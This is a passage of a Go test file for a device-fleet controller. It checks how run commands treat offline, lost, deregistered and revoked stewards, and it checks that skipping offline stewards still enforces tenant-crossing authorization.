		business.StewardStatusDormant:      true,
		business.StewardStatusDeregistered: true,
		business.StewardStatusRevoked:      true,
	} {
		rec := httptest.NewRecorder()
		kept, skipped, ok := server.skipOfflineRunTargets(rec, true, []fleet.StewardResult{
			{ID: "s-active", Status: string(business.StewardStatusActive)},
			{ID: "s-other", Status: string(status)},
		})
		require.True(t, ok, status)
		if offline {
			assert.Equal(t, []string{"s-other"}, skipped, status)
			assert.Len(t, kept, 1, status)
			continue
		}
		assert.Empty(t, skipped, status)
		assert.Len(t, kept, 2, status)
	}
}

// TestPostRunCommand_SkipOffline_CrossingStillJudgesSkippedStewards: a skipped steward is
// authorized like any other match, so skip_offline does not get a root caller past the
// tenant-crossing challenge.
func TestPostRunCommand_SkipOffline_CrossingStillJudgesSkippedStewards(t *testing.T) {
	t.Parallel()
	lost := runStewardMSP
	lost.Status = string(business.StewardStatusLost)
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardRoot, lost})
	body := signedCommandBody(t, server, "root-operator-run", "all", []string{"steward-root", "steward-msp"})
	body["skip_offline"] = true

	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command", boundRootScopedPrincipal("root-operator-run"), body)

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assert.NotContains(t, rec.Body.String(), "steward-msp")
	assertNoRunCreated(t, manager)
}

// TestPostRunCommand_SkipOffline_WebAuthnNeedsNoManifestForSkipped: an offline steward for
// which no roster manifest can be built does not refuse a run that leaves it out.
func TestPostRunCommand_SkipOffline_WebAuthnNeedsNoManifestForSkipped(t *testing.T) {
	t.Parallel()
	f, p, ids := newWebAuthnRunFixture(t)
	f.server.fleetQuery = &staticRunFleetQuery{results: []fleet.StewardResult{
		{ID: ids[0], Status: string(business.StewardStatusActive)},
		{ID: "steward-no-manifest", Status: string(business.StewardStatusLost)},
	}}
	signed := []string{ids[0], "steward-no-manifest"}
	body := webAuthnRunBody(t, f, runCmdEnvelope(signed))
	body["target"] = "all"
	body["skip_offline"] = true

	rec := postRunWithPrincipal(t, f.server.handlePostRunCommand, "/api/v1/runs/command", p, body)

	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	queued := f.server.runExecutionQueue.PeekForDevice(ids[0])
	require.Len(t, queued, 1)
	assert.Equal(t, signed, queued[0].Metadata["targets"])
	assert.Empty(t, f.server.runExecutionQueue.PeekForDevice("steward-no-manifest"))
}

// useServerFleetQuery puts back the fleet query New gives a server, over its real
// controller service, after a setup helper replaced it.
func useServerFleetQuery(server *Server) {
	server.fleetQuery = fleet.NewMemoryQuery(&controllerServiceAdapter{svc: server.controllerService})
}

// seedStewardInStatus registers a steward of tenantID with the real controller service
// and moves its record in st from connected to status.
func seedStewardInStatus(t *testing.T, server *Server, st business.StewardStore, tenantID string, status business.StewardStatus) string {
	t.Helper()
	id := registerTestStewardWithDNA(t, server, map[string]string{"hostname": "h-" + string(status), "os": "linux"}, tenantID)
	seedSteward(t, st, &business.StewardRecord{ID: id, TenantID: tenantID, Status: business.StewardStatusRegistered})
	server.controllerService.EnsureSteward(id, "", "active")
	if status != business.StewardStatusActive {
		moved, err := st.TransitionStewardStatus(context.Background(), id, status,
			business.StewardStatusRegistered, business.StewardStatusActive)
		require.NoError(t, err)
		require.True(t, moved)
	}
	return id
}

// assertFleetReports is the precondition of the retired-steward tests: the server's
// fleet query returns exactly these stewards with these statuses.
func assertFleetReports(t *testing.T, server *Server, want map[string]business.StewardStatus) {
	t.Helper()
	results, err := server.fleetQuery.Search(context.Background(), fleet.Filter{})
	require.NoError(t, err)
	got := make(map[string]business.StewardStatus, len(results))
	for _, res := range results {
		got[res.ID] = business.StewardStatus(res.Status)
	}
	require.Equal(t, want, got, "seeded fleet statuses")
}

// seedOneStewardPerReach seeds tenantID with an active, a lost, a deregistered and a
// revoked steward in one real steward store.
func seedOneStewardPerReach(t *testing.T, server *Server, tenantID string) (active, lost, deregistered, revoked string) {
	t.Helper()
	seedTenantTree(t, server)
	st := wireSharedStewardStore(t, server)
	active = seedStewardInStatus(t, server, st, tenantID, business.StewardStatusActive)
	lost = seedStewardInStatus(t, server, st, tenantID, business.StewardStatusLost)
	deregistered = seedStewardInStatus(t, server, st, tenantID, business.StewardStatusDeregistered)
	revoked = seedStewardInStatus(t, server, st, tenantID, business.StewardStatusRevoked)
	assertFleetReports(t, server, map[string]business.StewardStatus{
		active:       business.StewardStatusActive,
		lost:         business.StewardStatusLost,
		deregistered: business.StewardStatusDeregistered,
		revoked:      business.StewardStatusRevoked,
	})
	return active, lost, deregistered, revoked
}

// TestPostRunCommand_All_LeavesOutRetiredStewards: a run to "all" has a job and a
// queue entry for the active and the lost steward only.
func TestPostRunCommand_All_LeavesOutRetiredStewards(t *testing.T) {
	t.Parallel()
	server, manager, queue := setupRunServer(t, nil)
	useServerFleetQuery(server)
	active, lost, deregistered, revoked := seedOneStewardPerReach(t, server, "msp-a")
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")

	devices := runJobDevices(t, server, manager, caller, "all", []string{active, lost})

	assert.ElementsMatch(t, []string{active, lost}, devices)
	assert.Len(t, queue.PeekForDevice(active), 1)
	assert.Len(t, queue.PeekForDevice(lost), 1)
	assert.Empty(t, queue.PeekForDevice(deregistered))
	assert.Empty(t, queue.PeekForDevice(revoked))
	assert.Equal(t, 2, queue.GetTotalQueueDepth())
}

// TestPostRunCommand_RetiredSteward_RunCompletesAndIDRefused: a deregistered steward
// gets no job that would keep a run to "all" open, and naming it matches nothing.
func TestPostRunCommand_RetiredSteward_RunCompletesAndIDRefused(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	server, manager, queue := setupRunServer(t, nil)
	useServerFleetQuery(server)
	seedTenantTree(t, server)
	st := wireSharedStewardStore(t, server)
	active := seedStewardInStatus(t, server, st, "msp-a", business.StewardStatusActive)
	deregistered := seedStewardInStatus(t, server, st, "msp-a", business.StewardStatusDeregistered)
	assertFleetReports(t, server, map[string]business.StewardStatus{
		active:       business.StewardStatusActive,
		deregistered: business.StewardStatusDeregistered,
	})
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")

	rec := postRunCommand(t, server, caller, signedCommandBody(t, server, caller.ID, "id:"+deregistered, []string{deregistered}))
	require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
	assert.Equal(t, "NO_TARGETS_MATCHED", codeOf(t, rec))
	assertNoRunCreated(t, manager)
	assert.Zero(t, queue.GetTotalQueueDepth())

	rec = postRunCommand(t, server, caller, signedCommandBody(t, server, caller.ID, "all", []string{active}))
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	runs, err := manager.ListRuns(ctx, "", 100, 0)
	require.NoError(t, err)
	require.Len(t, runs, 1)
	jobs, err := manager.ListRunJobs(ctx, runs[0].RunID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	assert.Equal(t, active, jobs[0].DeviceID)

	require.NoError(t, manager.RecordJobCompletion(ctx, runs[0].RunID, jobs[0].JobID, jobs[0].ExecutionID, false))
	run, err := manager.GetRun(ctx, runs[0].RunID)
	require.NoError(t, err)
	assert.Equal(t, controllerrun.RunStatusCompleted, run.Status)
}
